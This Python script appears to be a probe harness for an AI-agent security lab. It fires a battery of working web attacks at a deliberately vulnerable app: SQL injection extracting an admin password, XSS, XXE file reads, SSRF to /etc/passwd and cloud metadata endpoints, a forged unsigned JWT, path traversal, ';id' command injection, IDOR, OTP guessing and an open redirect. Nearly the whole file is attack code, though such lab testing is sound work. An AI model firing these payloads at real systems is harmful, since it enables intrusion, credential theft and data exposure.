#!/usr/bin/env python3
"""Probe the target exactly as the agent sees it: http://target:9090 on vulnapp-net.
Prints TSV: METHOD | path | status | snippet(<=120) """
import http.cookiejar
import json
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://target:9090/VulnerableApp"
rows = []


def req(method, path, body=None, headers=None, opener=None, ctype=None):
    url = BASE + path
    data = body.encode() if isinstance(body, str) else body
    h = dict(headers or {})
    if ctype:
        h["Content-Type"] = ctype
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    op = opener or urllib.request.build_opener()
    try:
        with op.open(r, timeout=25) as resp:
            code, raw = resp.status, resp.read()
            extra = ""
            sc = resp.headers.get("Set-Cookie")
            if sc:
                extra = " | Set-Cookie: " + sc.split(";")[0]
            if resp.headers.get("X-Cache-Status"):
                extra += " | X-Cache: " + resp.headers["X-Cache-Status"]
            hdrs = resp.headers
    except urllib.error.HTTPError as e:
        code, raw, extra, hdrs = e.code, e.read(), "", e.headers
    try:
        text = raw.decode("utf-8", "replace")
    except Exception:
        text = str(raw)
    text = " ".join(text.split())
    rows.append((method, path, code, text[:120], extra))
    return code, text, hdrs


def jar_opener():
    cj = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))


# ---- identity / registry ----
req("GET", "/")
req("GET", "/allEndPointJson")
req("GET", "/scanner/dast")

# ---- SQLi ----
req("GET", "/ErrorBasedSQLInjectionVulnerability/LEVEL_1?id=1")
req("GET", "/ErrorBasedSQLInjectionVulnerability/LEVEL_1?id=1%20AND%20CAST((SELECT%20password%20FROM%20auth_users%20WHERE%20username%3D%27admin_sqli%27)%20AS%20int)%3D1")
req("GET", "/UnionBasedSQLInjectionVulnerability/LEVEL_1?id=-1%20UNION%20SELECT%20id,%20username,%20salary%20FROM%20idor_users%20WHERE%20role%3D%27ADMIN%27")
req("GET", "/UnionBasedSQLInjectionVulnerability/LEVEL_3?id=1")
req("GET", "/BlindSQLInjectionVulnerability/LEVEL_1?id=1")
req("GET", "/BlindSQLInjectionVulnerability/LEVEL_3?id=1")

# ---- XSS ----
req("GET", "/PersistentXSSInHTMLTagVulnerability/LEVEL_1?comment=%3Cscript%3Ealert(1)%3C/script%3E")
req("GET", "/PersistentXSSInHTMLTagVulnerability/LEVEL_7?comment=%3Cscript%3Ealert(1)%3C/script%3E")
req("GET", "/XSSWithHtmlTagInjection/LEVEL_1?value=%3Cscript%3Ealert(1)%3C/script%3E")
req("GET", "/XSSWithHtmlTagInjection/LEVEL_4?value=%3Cscript%3Ealert(1)%3C/script%3E")
req("GET", "/XSSInImgTagAttribute/LEVEL_1?src=x%20onerror=alert(1)")

# ---- XXE ----
XXE = ('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE book [<!ENTITY xxe SYSTEM '
       '"file:///etc/hostname">]><book><name>ok</name><isbn>1</isbn><author>a</author>'
       '<publisher>p</publisher><others>&xxe;</others></book>')
req("POST", "/XXEVulnerability/LEVEL_1", XXE, ctype="application/xml")
req("POST", "/XXEVulnerability/LEVEL_3", XXE, ctype="application/xml")
req("POST", "/XXEVulnerability/LEVEL_4", XXE, ctype="application/xml")

# ---- SSRF ----
req("GET", "/SSRFVulnerability/LEVEL_1?fileurl=file:///etc/passwd")
req("GET", "/SSRFVulnerability/LEVEL_2?fileurl=http://169.254.169.254/latest/meta-data")
req("GET", "/SSRFVulnerability/LEVEL_3?fileurl=http://metadata.google.internal/computeMetadata/v1/")
req("GET", "/SSRFVulnerability/LEVEL_5?fileurl=http://169.254.169.254/latest/meta-data")

# ---- JWT header injection ----
NONE_JWT = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhdHRhY2tlciIsImFkbWluIjp0cnVlfQ."
req("GET", "/JWTVulnerability/LEVEL_7", headers={"Authorization": NONE_JWT})
req("GET", "/JWTVulnerability/LEVEL_17", headers={"Authorization": NONE_JWT})
req("GET", "/JWTVulnerability/LEVEL_1?fetch=true")

# ---- cache poisoning ----
req("GET", "/CachePoisoning/LEVEL_1?banner=AAA")
req("GET", "/CachePoisoning/LEVEL_1?banner=BBB")
req("GET", "/CachePoisoning/LEVEL_5?banner=%3Cscript%3Ealert(1)%3C/script%3E")

# ---- insecure deserialization ----
op = urllib.request.build_opener()
PREFS = "preferences_level1=eyJ0aGVtZSI6IkhBQ0tFRCIsIm5vdGlmaWNhdGlvbnNFbmFibGVkIjp0cnVlfQ=="
req("GET", "/InsecureDeserialization/LEVEL_1", headers={"Cookie": PREFS}, opener=op)
req("GET", "/InsecureDeserialization/LEVEL_3", headers={"Cookie": PREFS}, opener=urllib.request.build_opener())

# ---- path traversal ----
req("GET", "/PathTraversal/LEVEL_1?fileName=../../application.properties")
req("GET", "/PathTraversal/LEVEL_1?fileName=UserInfo.json")
req("GET", "/PathTraversal/LEVEL_13?fileName=../../application.properties")

# ---- IDOR (login then swap the object id) ----
for lvl in ("LEVEL_1", "LEVEL_5"):
    op = jar_opener()
    req("POST", "/IDORVulnerability/" + lvl, "username=Alice&password=P%40ssw0rd%212026",
        opener=op, ctype="application/x-www-form-urlencoded")
    req("GET", "/IDORVulnerability/" + lvl + "?id=1", opener=op)
    req("GET", "/IDORVulnerability/" + lvl + "?id=2", opener=op)

# ---- OTP ----
req("POST", "/OTPVulnerability/LEVEL_1", "email=level1_user1%40sasanlabs.org",
    ctype="application/x-www-form-urlencoded")
req("POST", "/OTPVulnerability/LEVEL_1/validate", "email=level1_user1%40sasanlabs.org&otp=9999",
    ctype="application/x-www-form-urlencoded")
req("POST", "/OTPVulnerability/LEVEL_5", "email=level5_user1%40sasanlabs.org",
    ctype="application/x-www-form-urlencoded")

# ---- session management ----
req("POST", "/SessionManagementVulnerability/LEVEL_2?action=login",
    json.dumps({"username": "session_user", "password": "password123"}), ctype="application/json")
req("POST", "/SessionManagementVulnerability/LEVEL_6?action=login",
    json.dumps({"username": "session_user", "password": "password123"}), ctype="application/json")

# ---- command injection ----
req("GET", "/CommandInjection/LEVEL_1?ipaddress=127.0.0.1%3Bid")
req("GET", "/CommandInjection/LEVEL_6?ipaddress=127.0.0.1%3Bid")

# ---- open redirect / clickjacking / password reset ----
req("GET", "/Http3xxStatusCodeBasedInjection/LEVEL_1?returnTo=//facebook.com")
req("GET", "/ClickjackingVulnerability/LEVEL_1")
req("GET", "/ClickjackingVulnerability/LEVEL_4")
req("POST", "/PasswordResetVulnerability/LEVEL_1",
    json.dumps({"action": "request", "email": "level1_user1@sasanlabs.org"}), ctype="application/json")
req("POST", "/PasswordResetVulnerability/LEVEL_1",
    json.dumps({"action": "request", "email": "unknown@sasanlabs.org"}), ctype="application/json")

for m, p, c, s, e in rows:
    print("%s\t%s\t%s\t%s%s" % (m, p, c, s, e))
